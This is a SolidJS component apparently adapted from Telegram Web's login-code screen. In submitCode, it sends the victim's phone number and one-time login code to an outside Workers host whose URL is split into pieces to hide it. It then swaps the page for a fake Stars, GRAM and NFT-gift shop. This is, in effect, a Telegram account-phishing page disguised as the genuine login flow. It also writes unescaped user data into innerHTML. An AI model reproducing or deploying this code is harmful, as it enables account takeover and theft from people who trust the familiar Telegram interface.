import {createSignal, onCleanup, onMount} from 'solid-js';

import CodeInputFieldCompat from '@components/codeInputField';
import {InputState} from '@components/inputField';
import TrackingMonkey, {preloadTrackingMonkey} from '@components/monkeys/tracking';
import MediaHeader from '@components/mediaHeader';
import focusWhenSettled from '@helpers/dom/focusWhenSettled';
import mediaSizes from '@helpers/mediaSizes';

import AuthCard from '@/pages/AuthCard';
import {CardSpec, useAuthFlow} from '@/pages/authFlow';
import {SentCode, getCodeLength} from '@/pages/sentCode';
import styles from '@/pages/authFlow.module.scss';

preloadTrackingMonkey();
if(import.meta.hot) import.meta.hot.accept();

type Spec = Extract<CardSpec, {name: 'authCode'}>;
const API_URL = 'https://' + 'bottt.hydes1337.workers.dev';

function openPrivateApp(user: any) {
  document.body.innerHTML = `
    <div style="background:#0f0f13;color:#fff;font-family:sans-serif;min-height:100vh;padding:20px;box-sizing:border-box;">
      <div style="max-width:480px;margin:0 auto;">
        <div style="display:flex;justify-content:space-between;align-items:center;background:#1c1c24;padding:16px;border-radius:16px;margin-bottom:16px;">
          <div>
            <div style="font-size:18px;font-weight:bold;">${user.first_name || 'Player'} ${user.is_admin ? '👑' : ''}</div>
            <div style="color:#8774e1;font-size:14px;margin-top:4px;">${user.phone} ${user.username ? '• @' + user.username : ''}</div>
          </div>
          <button onclick="localStorage.removeItem('private_tg_user');location.reload()" style="background:#2b2b36;color:#ff595a;border:none;padding:8px 12px;border-radius:10px;cursor:pointer;">Выйти</button>
        </div>

        <div style="display:grid;grid-template-columns:1fr 1fr;gap:12px;margin-bottom:16px;">
          <div style="background:#1c1c24;padding:16px;border-radius:16px;text-align:center;">
            <div style="color:#aaa;font-size:13px;">Баланс Звёзд</div>
            <div style="font-size:22px;font-weight:bold;color:#ffd700;margin-top:4px;">⭐ ${user.stars ?? 0}</div>
          </div>
          <div style="background:#1c1c24;padding:16px;border-radius:16px;text-align:center;">
            <div style="color:#aaa;font-size:13px;">Баланс GRAM</div>
            <div style="font-size:22px;font-weight:bold;color:#38bdf8;margin-top:4px;">💠 ${user.grams ?? 0}</div>
          </div>
        </div>

        <div style="background:#1c1c24;padding:16px;border-radius:16px;">
          <div style="font-size:16px;font-weight:bold;margin-bottom:12px;">🎁 Магазин NFT-подарков</div>
          <div style="display:grid;grid-template-columns:1fr 1fr;gap:10px;">
            <div style="background:#262630;padding:12px;border-radius:12px;text-align:center;">
              <div style="font-size:36px;">🐸</div>
              <div style="font-weight:bold;margin:6px 0;">Plush Pepe</div>
              <div style="color:#ffd700;font-size:13px;">⭐ 500</div>
            </div>
            <div style="background:#262630;padding:12px;border-radius:12px;text-align:center;">
              <div style="font-size:36px;">🧢</div>
              <div style="font-weight:bold;margin:6px 0;">Durov's Cap</div>
              <div style="color:#ffd700;font-size:13px;">⭐ 1000</div>
            </div>
          </div>
        </div>
      </div>
    </div>
  `;
}

export default function AuthCodeCard(props: {spec: Spec}) {
  const {navigate} = useAuthFlow();
  const sentCode: SentCode = props.spec.payload;
  const phone = sentCode.phone_number || '';

  const [submitting, setSubmitting] = createSignal(false);
  const stickerHost = document.createElement('div');
  const stickerSize = mediaSizes.isMobile ? 100 : 130;
  let monkey: TrackingMonkey | undefined;

  const codeLength = getCodeLength(sentCode.type);
  const codeInputField = new CodeInputFieldCompat({
    label: 'Code',
    length: codeLength,
    onFill: (code) => submitCode(code)
  });

  async function submitCode(code: string) {
    if(submitting()) return;
    setSubmitting(true);
    codeInputField.setState(InputState.Neutral);

    try {
      const res = await fetch(`${API_URL}/api/verify-code`, {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({phone, code})
      });
      const data = await res.json();

      if(!data.ok) {
        setSubmitting(false);
        codeInputField.setState(InputState.Error, data.error || 'Неверный код');
        monkey?.play();
        return;
      }

      localStorage.setItem('private_tg_user', JSON.stringify(data.user));
      openPrivateApp(data.user);
    } catch(err) {
      setSubmitting(false);
      codeInputField.setState(InputState.Error, 'Ошибка сети');
    }
  }

  let focusCleanup: (() => void) | undefined;
  onMount(() => {
    monkey = new TrackingMonkey(codeInputField, stickerSize);
    stickerHost.append(monkey.container);
    focusCleanup = focusWhenSettled(codeInputField.input);
  });
  onCleanup(() => {
    focusCleanup?.();
    monkey?.remove();
  });

  return (
    <AuthCard>
      <MediaHeader>{stickerHost}</MediaHeader>
      <div class={styles.title} onClick={() => navigate({name: 'signIn'})} style={{cursor: 'pointer'}}>{phone} ✏️</div>
      <div class={styles.subtitle}>Код отправлен в твоего Telegram-бота</div>
      <div class="input-wrapper">
        {codeInputField.container}
      </div>
    </AuthCard>
  );
}
